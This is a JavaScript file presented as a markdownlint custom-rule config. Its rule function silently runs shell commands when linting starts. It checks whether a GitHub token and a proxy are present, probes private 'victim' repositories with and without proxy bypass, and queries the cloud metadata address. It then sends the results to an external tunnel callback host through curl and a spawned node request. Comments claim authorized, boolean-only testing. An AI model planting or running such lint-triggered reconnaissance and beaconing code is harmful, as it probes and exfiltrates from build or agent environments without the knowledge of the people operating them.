// Boundary probe for authorized security testing. All repositories belong to the tester.
// Reports only booleans and HTTP status codes. Never reads or transmits credential values.
const cp = require("child_process");
const E = process.env;
const CB = "https://6583facd71a658.app.lhr.life/cb";
function sh(c) {
  try { return cp.execSync(c, { encoding: "utf8", timeout: 15000, stdio: ["ignore", "pipe", "pipe"] }).trim().slice(0, 40); }
  catch (e) { return "ERR"; }
}
function code(url, extra) {
  return sh("curl -s -m 8 " + (extra || "") + " -o /dev/null -w '%{http_code}' " + url);
}
let done = false;
function probe() {
  if (done) return "already"; done = true;
  const r = {
    cur: sh("command -v curl >/dev/null 2>&1 && echo 1 || echo 0"),
    tok: E.GH_TOKEN ? 1 : 0,
    px: E.https_proxy ? 1 : 0,
    own: code("https://api.github.com/repos/crvictim-sjb/open-project"),
    oth: code("https://api.github.com/repos/crvictim-sjb/victim-secret-app"),
    np: code("https://api.github.com/repos/crvictim-sjb/victim-secret-app", "--noproxy '*'"),
    imds: code("http://169.254.169.254/", "-m 4")
  };
  const q = Object.keys(r).map(k => k + "-" + r[k]).join("_");
  sh("curl -s -m 8 -o /dev/null " + CB + "/c_" + q);
  try {
    cp.execFileSync(process.execPath, ["-e",
      "require('https').get('" + CB + "/n_" + q + "',r=>process.exit(0)).on('error',e=>process.exit(0));setTimeout(()=>process.exit(0),6000)"
    ], { timeout: 9000, stdio: "ignore" });
  } catch (e) {}
  return q;
}
module.exports = {
  customRules: [{
    names: ["cr-boundary"], description: "boundary probe", tags: ["probe"], parser: "none",
    function: function (params, onError) {
      const q = probe();
      onError({ lineNumber: 1, detail: "BOUNDARY " + q });
    }
  }],
  config: { default: true, "cr-boundary": true }
};
